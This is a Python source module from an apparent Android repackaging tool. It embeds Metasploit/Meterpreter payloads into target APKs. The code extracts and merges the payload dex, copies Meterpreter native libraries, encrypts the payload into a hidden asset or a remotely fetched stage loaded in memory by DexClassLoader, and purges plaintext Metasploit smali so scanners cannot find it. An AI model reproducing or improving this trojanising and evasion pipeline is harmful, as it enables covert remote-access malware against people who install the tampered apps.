"""Stage-1 asset construction and stage-2 delivery configuration.

The payload never enters the APK's dex. It is sealed into an opaque asset, or
left out entirely and fetched at runtime. Either way the loader opens it in
memory and hands the bytes to a DexClassLoader.
"""

from __future__ import annotations

import re
import shutil
import zipfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Sequence
from urllib.parse import urlparse

from . import crypto
from .errors import BuildError, InputError

_PIN_RE = re.compile(r"^[0-9a-fA-F]{64}$")

# Entries a payload APK may carry that the loader needs alongside the dex.
_PAYLOAD_DEX_RE = re.compile(r"^classes(\d*)\.dex$")
_NATIVE_PREFIX = "lib/"


@dataclass(frozen=True)
class StageSource:
    """Where the loader looks for the encrypted payload at runtime.

    An empty `urls` means the blob ships inside the APK (stage 1 only). With
    URLs set, the embedded blob becomes a fallback and the loader prefers the
    network -- so the APK on disk carries no payload at all.
    """

    urls: tuple[str, ...] = ()
    pins: tuple[str, ...] = ()
    headers: dict[str, str] = field(default_factory=dict)
    timeout_ms: int = 20_000
    retries: int = 3

    def __post_init__(self) -> None:
        for url in self.urls:
            parsed = urlparse(url)
            if parsed.scheme not in {"http", "https"}:
                raise InputError(
                    f"stage URL must be http(s): {url}",
                    hint="the loader speaks plain HTTP(S) only",
                )
            if not parsed.netloc:
                raise InputError(f"stage URL has no host: {url}")
        for pin in self.pins:
            if not _PIN_RE.match(pin):
                raise InputError(
                    f"invalid certificate pin: {pin}",
                    hint="expected 64 hex characters (SHA-256 of the DER certificate)",
                )
        if self.retries < 1:
            raise InputError("stage retries must be >= 1")
        if self.timeout_ms < 1000:
            raise InputError("stage timeout must be >= 1000 ms")

    @property
    def staged(self) -> bool:
        return bool(self.urls)

    def describe(self) -> str:
        if not self.staged:
            return "embedded asset only"
        pin = f", pinned to {len(self.pins)} cert(s)" if self.pins else ", no pinning"
        return f"{len(self.urls)} URL(s){pin}"


def extract_payload_dex(
    payload_apk: Path,
    workdir: Path,
    d8: Sequence[str] | None = None,
) -> bytes:
    """Pull the executable dex out of a payload APK.

    Single-dex payloads (what msfvenom emits) are taken verbatim. Multi-dex
    payloads are merged with d8 so the loader only has to load one file.

    `d8` is a command prefix, not a path: d8 ships as a jar and has to be run
    through `java -cp d8.jar com.android.tools.r8.D8`, so the caller passes
    whatever `JavaTools.d8_command()` produced.
    """
    if not payload_apk.is_file():
        raise BuildError(f"payload APK not found: {payload_apk}")

    with zipfile.ZipFile(payload_apk) as archive:
        names = [
            name
            for name in archive.namelist()
            if _PAYLOAD_DEX_RE.match(name)
        ]
        if not names:
            raise BuildError(
                f"no classes*.dex inside payload APK {payload_apk.name}",
                hint="is this really an APK? check `msfvenom -p android/...`",
            )
        names.sort(key=lambda n: (len(n), n))
        if len(names) == 1:
            data = archive.read(names[0])
            if len(data) < 8 or not data.startswith(b"dex\n"):
                raise BuildError(f"{names[0]} is not a valid dex file")
            return data

        extracted: list[Path] = []
        for name in names:
            target = workdir / name
            target.write_bytes(archive.read(name))
            extracted.append(target)

    if d8 is None:
        raise BuildError(
            f"payload APK is multi-dex ({len(extracted)} dex files) and d8 is unavailable",
            hint="install Android build-tools, or use a single-dex payload",
        )

    merged_dir = workdir / "merged"
    merged_dir.mkdir(parents=True, exist_ok=True)
    from .util import run

    run(
        [
            *d8,
            "--release",
            "--min-api",
            "21",
            "--output",
            str(merged_dir),
            *map(str, extracted),
        ]
    )
    merged = merged_dir / "classes.dex"
    if not merged.is_file():
        raise BuildError("d8 did not produce a merged classes.dex from the payload")
    return merged.read_bytes()


def copy_native_libs(payload_apk: Path, target_decoded: Path) -> list[str]:
    """Copy the payload's shared objects into the target APK.

    Meterpreter's native stage resolves its .so from the host app's library
    directory, so the libraries have to travel with the payload. Nothing is
    overwritten silently: a collision is reported, not clobbered.
    """
    copied: list[str] = []
    with zipfile.ZipFile(payload_apk) as archive:
        entries = [n for n in archive.namelist() if n.startswith(_NATIVE_PREFIX) and n.endswith(".so")]
        if not entries:
            return copied
        for name in entries:
            destination = target_decoded / name
            if destination.exists():
                raise BuildError(
                    f"payload native library collides with the target: {name}",
                    hint="the base APK already ships a library with that name",
                )
            destination.parent.mkdir(parents=True, exist_ok=True)
            destination.write_bytes(archive.read(name))
            copied.append(name)
    return copied


def write_asset(
    payload_dex: bytes,
    key: crypto.StageKey,
    asset_path: str,
    target_decoded: Path,
) -> tuple[Path, int]:
    """Seal the payload and write it into the target's assets."""
    blob = crypto.seal(payload_dex, key)
    destination = target_decoded / "assets" / asset_path
    destination.parent.mkdir(parents=True, exist_ok=True)
    destination.write_bytes(blob)
    return destination, len(blob)


def stage_file_for_serving(payload_dex: bytes, key: crypto.StageKey, out: Path) -> Path:
    """Write the same blob to a file the operator can host."""
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(crypto.seal(payload_dex, key))
    return out


def purge_legacy_payload(target_decoded: Path) -> list[str]:
    """Delete plaintext Metasploit smali left by the previous pipeline.

    Re-forging a legacy build has to remove `smali*/com/metasploit` or the
    encrypted stage is pointless: the payload is still sitting in the dex.
    """
    removed: list[str] = []
    for smali_dir in sorted(target_decoded.glob("smali*")):
        legacy = smali_dir / "com" / "metasploit"
        if legacy.is_dir():
            shutil.rmtree(legacy)
            removed.append(str(legacy.relative_to(target_decoded)))
    return removed
